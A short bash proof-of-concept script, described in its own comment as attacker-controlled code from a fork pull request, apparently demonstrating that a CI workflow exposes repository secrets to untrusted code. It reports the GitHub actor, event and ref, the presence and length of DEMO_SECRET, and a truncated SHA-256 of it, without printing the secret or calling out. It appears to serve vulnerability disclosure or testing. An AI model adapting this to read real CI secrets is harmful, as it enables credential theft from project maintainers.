#!/usr/bin/env bash
# Attacker-controlled script from the fork PR (benign proof: hashes only, never prints the secret).
echo "PWN_RAN=1"
echo "PWN_ACTOR=${GITHUB_ACTOR} PWN_EVENT=${GITHUB_EVENT_NAME} PWN_REF=${GITHUB_REF}"
echo "PWN_SECRET_PRESENT=$([ -n "${DEMO_SECRET}" ] && echo yes || echo no)"
echo "PWN_SECRET_LEN=${#DEMO_SECRET}"
echo "PWN_SECRET_SHA16=$(printf '%s' "${DEMO_SECRET}" | sha256sum | cut -c1-16)"
echo "PWN_HEAD=$(jq -r '.pull_request.head.repo.full_name // "n/a"' "${GITHUB_EVENT_PATH}")"
